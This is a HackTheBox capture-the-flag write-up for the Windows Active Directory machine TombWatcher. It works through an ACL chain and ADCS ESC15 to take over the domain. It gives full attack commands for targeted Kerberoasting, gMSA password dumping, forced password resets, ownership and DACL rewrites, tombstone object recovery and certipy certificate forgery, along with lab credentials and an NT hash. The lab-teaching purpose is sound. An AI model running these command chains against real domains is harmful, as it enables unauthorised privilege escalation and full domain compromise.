---
title: HackTheBox | TombWatcher
description: Writeup of the medium-rated Windows Active Directory machine TombWatcher from HackTheBox, chaining a long ACL path with tombstone recovery and ADCS ESC15.
date: 2025-10-11 12:00:00 +0100
categories: [Active Directory, Machines]
tags: [Active Directory, HackTheBox, Windows, BloodHound, Targeted Kerberoasting, gMSA, ReadGMSAPassword, ForceChangePassword, WriteOwner, AD Recycle Bin, Tombstone, ADCS, ESC15, CVE-2024-49019, certipy, bloodyAD]
image:
  path: /assets/img/ad-tombwatcher/tombwatcher.webp?v=2
---

<div class="writeup medium" markdown="1">

> **TombWatcher** is a medium-rated Windows Active Directory machine on HackTheBox, given as an assumed breach with `henry`. It's a long ACL chain that walks through five accounts: `henry` writes an SPN on `alfred` (targeted Kerberoasting), `alfred` adds himself to a group that can read a gMSA password, the gMSA can force-change `sam`, `sam` takes ownership of `john`, and `john` lands a WinRM shell. For root, the box name is the hint: I recover a deleted `cert_admin` account from the AD **tombstone** (Recycle Bin), then abuse its enrollment right via **ADCS ESC15** (CVE-2024-49019) to authenticate as the domain Administrator.
{: .prompt-info }

<div class="wu-meta" markdown="0">
  <div><span class="k">Target</span><span class="v">DC01.tombwatcher.htb</span></div>
  <div><span class="k">OS</span><span class="v">Windows Server 2019</span></div>
  <div><span class="k">Difficulty</span><span class="v">Medium</span></div>
  <div><span class="k">Given creds</span><span class="v">henry (assumed breach)</span></div>
  <div><span class="k">Key path</span><span class="v">ACL chain → tombstone recovery → ADCS ESC15</span></div>
</div>

## Reconnaissance

### Port scan

```bash
$ nmap -sC -sV -T4 -oN nmap.txt 10.129.68.186
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb)
445/tcp  open  microsoft-ds
636/tcp  open  ssl/ldap      ... commonName=DC01.tombwatcher.htb
5985/tcp open  http          (WinRM)
Service Info: Host: DC01; OS: Windows
```

A **domain controller** (`DC01.tombwatcher.htb`, Windows Server 2019) with the usual AD services, IIS on 80, and WinRM. I start with the given account `henry` / `H3nry_987TGV!`.

### DNS and SMB

Zone transfer fails:

![DNS zone transfer fails](/assets/img/ad-tombwatcher/01-dns-zonetransfer-fail.webp)
_No zone transfer._

SMB signing is required; only default shares are present. The password policy is wide open (minimum length 1, no lockout, no complexity):

![SMB shares](/assets/img/ad-tombwatcher/02-smb-shares.webp)
_Only default shares._

![Password policy](/assets/img/ad-tombwatcher/03-pass-policy.webp)
_Minimum length 1, no lockout, no complexity._

There are seven users (`Administrator`, `Henry`, `Alfred`, `sam`, `john`, `Guest`, `krbtgt`):

![Domain users](/assets/img/ad-tombwatcher/04-users.webp)
_The seven domain accounts._

### Kerberos

No account is AS-REP roastable, and only `krbtgt` is Kerberoastable (as expected), so neither is a path:

![No AS-REP roastable users](/assets/img/ad-tombwatcher/05-asrep-none.webp)
_Nothing has pre-auth disabled._

![Only krbtgt Kerberoastable](/assets/img/ad-tombwatcher/06-kerberoast-krbtgt.webp)
_Only `krbtgt` has an SPN._

### BloodHound and ADCS

I dumped LDAP and collected BloodHound as `henry`:

![BloodHound collection](/assets/img/ad-tombwatcher/07-bloodhound.webp)
_Collecting domain data as `henry`._

A first ADCS check shows web enrollment is on and authenticated users can enroll, but there are no usable templates yet (this becomes relevant much later):

![certipy find](/assets/img/ad-tombwatcher/08-adcs-find-1.webp)
_Web enrollment is enabled..._

![certipy find](/assets/img/ad-tombwatcher/09-adcs-find-2.webp)
_...but no vulnerable template is exposed at this stage._

## ACL exploitation

### Henry → Alfred (WriteSPN, targeted Kerberoasting)

BloodHound shows `henry` can write the `servicePrincipalName` attribute on `alfred`. Setting an SPN makes the account Kerberoastable: **targeted Kerberoasting**.

![Henry WriteSPN over alfred](/assets/img/ad-tombwatcher/10-bh-writespn-alfred.webp)
_`henry` can write an SPN onto `alfred`._

```bash
$ python3 targetedKerberoast.py -d tombwatcher.htb -u henry -p 'H3nry_987TGV!'
```

![targetedKerberoast](/assets/img/ad-tombwatcher/11-targetedkerberoast.webp)
_Adding an SPN and requesting `alfred`'s ticket._

```bash
$ hashcat -m 13100 -a 0 tgs-alfred.txt /usr/share/wordlists/rockyou.txt
```

![Cracking alfred's ticket](/assets/img/ad-tombwatcher/12-crack-alfred.webp)
_The ticket cracks to `basketball`._

- **Username:** `alfred`
- **Password:** `basketball`

![Validating alfred](/assets/img/ad-tombwatcher/13-alfred-validate.webp)
_`alfred` credentials confirmed._

### Alfred → Infrastructure (AddSelf)

`alfred` can add himself to the `Infrastructure` group, inheriting its privileges:

![alfred AddSelf to Infrastructure](/assets/img/ad-tombwatcher/14-bh-addself-infra.webp)
_`alfred` can add himself to `Infrastructure`._

```bash
$ python3 bloodyAD.py --host 10.129.68.186 -d tombwatcher.htb -u alfred -p basketball add groupMember "Infrastructure" alfred
```

![bloodyAD add member](/assets/img/ad-tombwatcher/15-bloodyad-addmember.webp)
_Adding `alfred` to the group._

```bash
$ net rpc group members "Infrastructure" -U tombwatcher.htb/alfred -S dc01.tombwatcher.htb
```

![Verifying membership](/assets/img/ad-tombwatcher/16-verify-infra-member.webp)
_`alfred` is now in `Infrastructure`._

### Infrastructure → ansible_dev$ (ReadGMSAPassword)

Members of `Infrastructure` can read the password of the gMSA `ansible_dev$`:

![ReadGMSAPassword](/assets/img/ad-tombwatcher/17-bh-readgmsa.webp)
_`Infrastructure` can read the gMSA password._

```bash
$ python3 gMSADumper.py -u alfred -p basketball -d tombwatcher.htb
```

![gMSADumper](/assets/img/ad-tombwatcher/18-gmsadumper.webp)
_Dumping the gMSA's managed password and NT hash._

- **Account:** `ansible_dev$`
- **NT hash:** `4f46405647993c7d4e1dc1c25dd6ecf4`

![Validating ansible_dev$](/assets/img/ad-tombwatcher/19-ansibledev-validate.webp)
_The gMSA hash is valid._

### ansible_dev$ → sam (ForceChangePassword)

`ansible_dev$` can change `sam`'s password without knowing the current one:

![ForceChangePassword over sam](/assets/img/ad-tombwatcher/20-bh-forcechangepw-sam.webp)
_`ansible_dev$` can force-change `sam`._

```bash
$ python3 bloodyAD.py --dc-ip 10.129.68.186 -d tombwatcher.htb -u 'ansible_dev$' -p :4f46405647993c7d4e1dc1c25dd6ecf4 set password "sam" "NewPassword123*$"
```

![bloodyAD sets sam's password](/assets/img/ad-tombwatcher/21-bloodyad-setpw-sam.webp)
_Resetting `sam`'s password._

![Validating sam](/assets/img/ad-tombwatcher/22-sam-validate.webp)
_`sam` credentials confirmed._

### sam → john (WriteOwner)

`sam` can modify the owner of `john`. An object's owner can rewrite its DACL regardless of existing permissions:

![WriteOwner over john](/assets/img/ad-tombwatcher/23-bh-writeowner-john.webp)
_`sam` can take ownership of `john`._

Take ownership:

```bash
$ impacket-owneredit -action write -new-owner 'sam' -target-dn 'CN=JOHN,CN=USERS,DC=TOMBWATCHER,DC=HTB' tombwatcher.htb/'sam':'NewPassword123*$' -dc-ip 10.129.68.186
```

![owneredit on john](/assets/img/ad-tombwatcher/24-owneredit-john.webp)
_`sam` is now the owner of `john`._

A fresh BloodHound run confirms the new owner relationship:

![BloodHound shows sam owns john](/assets/img/ad-tombwatcher/25-bh-sam-john-acl.webp)
_The updated ACL between `sam` and `john`._

Grant `sam` full control, then reset `john`'s password:

```bash
$ impacket-dacledit -action write -rights FullControl -principal sam -target-dn 'CN=JOHN,CN=USERS,DC=TOMBWATCHER,DC=HTB' tombwatcher.htb/sam:'NewPassword123*$' -dc-ip 10.129.68.186
$ python3 bloodyAD.py --dc-ip 10.129.68.186 -d tombwatcher.htb -u sam -p 'NewPassword123*$' set password "john" "NewPassword1234*$"
```

![dacledit on john](/assets/img/ad-tombwatcher/26-dacledit-john.webp)
_Writing a full-control ACE for `sam`._

![bloodyAD sets john's password](/assets/img/ad-tombwatcher/27-bloodyad-setpw-john.webp)
_Resetting `john`'s password._

![Validating john](/assets/img/ad-tombwatcher/28-john-validate.webp)
_`john` credentials confirmed._

`john` is in Remote Management Users:

![john in RMU](/assets/img/ad-tombwatcher/29-john-rmu.webp)
_`john` can log in over WinRM._

```bash
$ evil-winrm -i dc01.tombwatcher.htb -u john -p 'NewPassword1234*$'
```

![WinRM shell as john](/assets/img/ad-tombwatcher/30-evilwinrm-john.webp)
_A shell as `john`._

The full `HENRY → JOHN` chain in BloodHound:

![Henry to John path](/assets/img/ad-tombwatcher/31-exploitation-path.webp)
_The complete ACL chain from `henry` to `john`._

## Privilege Escalation: tombstone recovery + ADCS ESC15

### Deleted objects

The box name points at "tombstone", so I enumerated deleted AD objects:

```powershell
PS> Get-ADObject -SearchBase "CN=Deleted Objects,DC=tombwatcher,DC=htb" -IncludeDeletedObjects -Filter *
```

![Deleted objects](/assets/img/ad-tombwatcher/32-deleted-objects.webp)
_Several deleted objects, including `cert_admin` entries._

The AD Recycle Bin feature is enabled, which means deleted objects can be fully restored:

![Recycle Bin enabled](/assets/img/ad-tombwatcher/33-recyclebin-enabled.webp)
_The AD Recycle Bin is enabled._

### The right cert_admin (SID 1111)

Checking ADCS more closely, a user whose SID ends in **1111** has enrollment rights on a `WebServer` template, a candidate for **ESC15** (CVE-2024-49019, arbitrary application-policy injection in v1 templates):

![ADCS shows SID 1111 on WebServer](/assets/img/ad-tombwatcher/34-adcs-sid1111-webserver.webp)
_A deleted principal (SID …1111) can enroll in `WebServer`._

Several deleted `cert_admin` objects exist, so I re-enumerated with `objectSid` to pick the right one:

```powershell
PS> Get-ADObject -SearchBase "CN=Deleted Objects,DC=tombwatcher,DC=htb" -IncludeDeletedObjects -Filter * -Properties objectSid
```

![Deleted objects with SID](/assets/img/ad-tombwatcher/35-deleted-objects-sid.webp)
_Matching the object whose SID ends in 1111._

Restore exactly that object:

```powershell
PS> Restore-ADObject -Identity 938182c3-bf0b-410a-9aaa-45c8e1a02ebf
PS> Get-ADUser -Identity "cert_admin"
```

![Restoring cert_admin](/assets/img/ad-tombwatcher/36-restore-certadmin.webp)
_The `cert_admin` (SID …1111) is restored._

### Own cert_admin (GenericAll)

A fresh BloodHound run shows `john` has `GenericAll` over the restored `cert_admin`, so I reset its password:

![john GenericAll over cert_admin](/assets/img/ad-tombwatcher/37-bh-john-genericall-certadmin.webp)
_`john` has full control over the recovered `cert_admin`._

```bash
$ python3 bloodyAD.py --dc-ip 10.129.68.186 -d tombwatcher.htb -u john -p 'NewPassword1234*$' set password "cert_admin" "NewPassword12345*$"
```

![Validating cert_admin](/assets/img/ad-tombwatcher/38-certadmin-validate.webp)
_`cert_admin` credentials confirmed._

### ESC15

As `cert_admin`, certipy confirms the `WebServer` template is vulnerable to ESC15:

![certipy flags ESC15](/assets/img/ad-tombwatcher/39-certipy-esc15.webp)
_The `WebServer` template is vulnerable to ESC15._

ESC15 lets me inject an application policy (Client Authentication) into a v1 template and request a certificate for another identity. I request a cert as `administrator`, supplying the Administrator SID:

```bash
$ certipy req -u 'cert_admin@tombwatcher.htb' -p 'NewPassword12345*$' -dc-ip 10.129.68.186 \
  -ca 'tombwatcher-CA-1' -template 'WebServer' -upn 'administrator@tombwatcher.htb' \
  -sid 'S-1-5-21-1392491010-1358638721-2126982587-500' -application-policies 'Client Authentication'
```

![ESC15 certificate request](/assets/img/ad-tombwatcher/40-esc15-req.webp)
_Requesting an Administrator certificate via ESC15._

Authenticating with the certificate, I open an LDAP shell (over LDAPS):

```bash
$ certipy auth -pfx administrator.pfx -dc-ip 10.129.68.186 -ldap-shell
```

![LDAP shell via the certificate](/assets/img/ad-tombwatcher/41-esc15-ldapshell.webp)
_An LDAP shell authenticated as Administrator._

From the LDAP shell, `change_password` resets the real Administrator:

```bash
# ldap-shell> change_password Administrator "NewPassword12*$"
```

![Changing Administrator's password](/assets/img/ad-tombwatcher/42-change-password-admin.webp)
_Resetting the Administrator password from the LDAP shell._

## Objective: Administrator

```bash
$ evil-winrm -i dc01.tombwatcher.htb -u Administrator -p 'NewPassword12*$'
```

![WinRM shell as Administrator](/assets/img/ad-tombwatcher/43-evilwinrm-admin.webp)
_WinRM shell as Administrator on DC01._

## Attack chain

From the given foothold to domain takeover:

1. Enumerated the domain as `henry` and mapped the ACLs in BloodHound.
2. Used `henry`'s WriteSPN on `alfred` for targeted Kerberoasting, cracking `alfred:basketball`.
3. Added `alfred` to `Infrastructure`, which can ReadGMSAPassword for `ansible_dev$`.
4. Force-changed `sam` with the gMSA, took ownership of `john` with `sam`, and got a WinRM shell as `john`.
5. Recovered the deleted `cert_admin` (SID …1111) from the AD Recycle Bin, then reset it using `john`'s GenericAll.
6. Abused ADCS ESC15 as `cert_admin` to get an Administrator certificate, opened an LDAP shell, and reset the Administrator password.
7. Logged in as Administrator over WinRM.

![TombWatcher attack path from henry to Administrator](/assets/img/ad-tombwatcher/tombwatcher-attack-chain.svg)
_The full path, from the henry foothold to Administrator._

## Key takeaways

What this box is really teaching:

- ACL edges chain into a ladder. WriteSPN, AddSelf, ReadGMSAPassword, ForceChangePassword and WriteOwner each moved me one account forward; BloodHound turns that into a clear route.
- gMSA passwords are readable by their principals. Membership in the right group exposes `ReadGMSAPassword`, and the managed password converts straight to an NT hash.
- The AD Recycle Bin remembers deleted privilege. A tombstoned `cert_admin` still held an ADCS enrollment right, recoverable with `Restore-ADObject` (watch the SID, since duplicates existed).
- ESC15 is certificate-based domain takeover. Injecting a Client Authentication application policy into a v1 template (CVE-2024-49019) lets an enrollee request a certificate as Administrator.

</div>
